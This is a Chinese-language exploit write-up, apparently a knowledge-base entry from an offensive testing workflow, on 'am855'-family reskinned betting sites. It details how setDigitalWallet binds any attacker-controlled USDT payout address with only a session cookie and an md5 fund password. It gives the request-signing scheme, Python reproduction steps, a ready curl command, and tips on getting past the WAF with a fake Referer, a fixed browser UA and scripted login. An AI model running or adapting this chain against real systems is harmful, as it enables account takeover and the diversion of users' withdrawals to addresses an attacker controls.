# am855 系换皮盘：登录态 + md5 资金密码即可绑定任意 USDT 收款地址（出款收款前置无二次验证）

## 0. 与同簇条目的关系（避免重复刷）
- `kb:719`（setVipSafePassword）：只覆盖「设置资金安全密码」这一道前置。
- `kb:612 / 709`：/tools/_ajax 网关的 md5 签名算法与伪 Referer 穿透 402 门。
- **本条目增量 = 第二道前置「USDT 收款地址绑定」（setDigitalWallet）同样无任何二次验证，并给出落库回显判据（cache/bankCardInit）+ 与登录（login 无验证码）串起来的一键全自动链。** 一道「资金密码」+ 一道「收款地址」都无二次验证，才是完整的出款资金凭证门槛绕过面。

## 1. 结论 / 影响面
- 影响 Actions（同一 `/tools/_ajax/<Action>` 网关）：
  - `setVipSafePassword`（首设资金密码）：见 kb:719。
  - `setDigitalWallet`（绑定数字钱包/收款地址）——**本文主角**。
  - `cache/bankCardInit`（读账户银行卡/数字钱包初始化数据，用于回显核对）。
- 缺陷本质：`setDigitalWallet` 只校验①登录态会话（JSESSIONID/__uuid）、②请求体 `safePassword` = `md5(资金密码明文)`。**不校验**短信验证码、邮箱、人脸、实名一致性（`validateBankRealname` 对任意中文姓名直通），也**不校验地址归属**——可把任意外部 USDT 地址绑到账户。
- 安全含义：出款链的两道资金凭证前置（资金密码 + 收款地址）在纯自动化登录态下均可一次性完成 → 可批量造出「带资金密码 + 已绑自控 USDT 收款地址」的可用出款账户，剩余唯一条件为余额>0。

## 2. 前置条件
1. 任一有效登录态（`Cookie: JSESSIONID=...; __uuid=...`）。获取方式：
   - 事件本任务已实证 **`POST /tools/_ajax/login` 纯账号密码即成功**（无图形/短信验证码），返回 `{"code":"success","data":{"user":{"accountId":...}}}` 并下发 JSESSIONID/__uuid；
   - 若目标对 login Action 有额外滑块，可用 playwright 真实浏览器加载 `/login`、JS 注入凭据点击登录（见同簇「浏览器真实登录拿会话」）。
2. 该账户已设置资金密码（`setVipSafePassword`，见 kb:719）；`safePassword` 必须与其一致。
3. 一个自控的 USDT TR20 收款地址（用于验证绑定是否真的落到我方地址）。

## 3. 签名算法（每个请求体必带）
```
wi(s)      = s.replace("2","B").replace("7","G")        # 各换皮站可能不同，务必回读本目标 bundle 复核
encryKey   = str(毫秒时间戳) + 随机数字串
encryValue = md5( "域名(不含协议)" + "/tools/_ajax/" + Action + wi(encryKey) )
```
响应体为 gzip/deflate + base64：先 base64 decode 再 gzip/zlib decompress。

## 4. 复现（判据链：设资金密码 → 绑地址 → 回显核对）
```python
import hashlib, time, random, json
HOST="<host>"; PORT=6524
def md5(s): return hashlib.md5(s.encode()).hexdigest()
def wi(k): return k.replace("2","B").replace("7","G")
def sign(a):
    k=str(int(time.time()*1000))+str(random.randint(0,10**15))
    return k, md5(HOST+"/tools/_ajax/"+a+wi(k))

SAFE="Abc123"
# STEP1 首设资金密码（若已有可跳过）
k,v=sign("setVipSafePassword")
# POST /tools/_ajax/setVipSafePassword  {"password":md5(SAFE),"encryKey":k,"encryValue":v}
# 期望 {"code":"success","msg":"安全密码设置成功"}；securityCenter 里 userHasSafePwd=1

# STEP2 绑定自控 USDT TR20 地址（safePassword 用 md5）
k,v=sign("setDigitalWallet")
body={"digitalWalletType":3,                      # 3 = USDT/TR20 类
      "walletAddress":"<自控 TR20 地址>",
      "customizeWalletName":None,
      "safePassword":md5(SAFE),
      "realName":"测试甲",                        # 任意中文名即可，validateBankRealname 不校验实名
      "encryKey":k,"encryValue":v}
# POST /tools/_ajax/setDigitalWallet  期望 {"code":"success","msg":"绑定成功"}

# STEP3 回显核对（证明真的落库）
k,v=sign("cache/bankCardInit")
# POST /tools/_ajax/cache/bankCardInit {}
# 期望 data.DigitalWallet 里出现 {id:..., accountId:<本号>, digitalWalletType:3,
#        walletAddress:"*****<后4位>", isBound:"0"}
```
curl 等价（已持有 Cookie，注意填自算签名）：
```
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -b "JSESSIONID=<sid>; __uuid=<uuid>" \
  -X POST "https://<host>:6524/tools/_ajax/setDigitalWallet" \
  --data '{"digitalWalletType":3,"walletAddress":"<TR20>","customizeWalletName":null,"safePassword":"<md5(Safe)>","realName":"测试甲","encryKey":"<k>","encryValue":"<sig>"}'
```

## 5. 判据
1. `setDigitalWallet` → `{"code":"success","msg":"绑定成功"}`。
2. `cache/bankCardInit` → `DigitalWallet` 数组出现本 `accountId` 下的记录，`walletAddress` 尾号与所填地址一致（脱敏显示）、`isBound` 存在。
3. 判定成立要点：绑定全过程**无**短信/邮箱/人脸/实名核验，且 `realName` 任意值均通过 ⇒ 出款收款前置可被任意登录态凭 md5 资金密码一次性改绑。

## 6. 失败常见原因
- `nologin` / `未登录访问需登录信息`：Cookie 没带或会话过期 → 重走 login / 浏览器登录。
- 绑定返回 code 非 success：`safePassword` 与账户实际资金密码不一致（必须传 md5，且为该账户已设的那个）；或签名不匹配（host 拼法/端口/wi 替换表/Action 用词）。
- 签名对但 404/无该 Action：不同换皮构建的 Action 名不同 → 在本目标 `assets/services-*.js` 里 grep `DigitalWallet`/`Wallet` 找真实 Action 名。
- 直连 403：openresty WAF 按 Action/UA 拦 → 固定浏览器 UA、在真实浏览器上下文内 fetch，或先过 402 门（伪 Referer+UA，见 kb:614）。
- DNS fake-ip/代理回 SPA 外壳：加 `--noproxy '*'`，必要时 `--resolve` 钉源站 IP。
- 只能绑、无法到账：本条目只证明**收款前置可配**；实际到账还需余额>0 + 出款工单被受理/打款，切勿把「绑定成功」写成「资金到账」。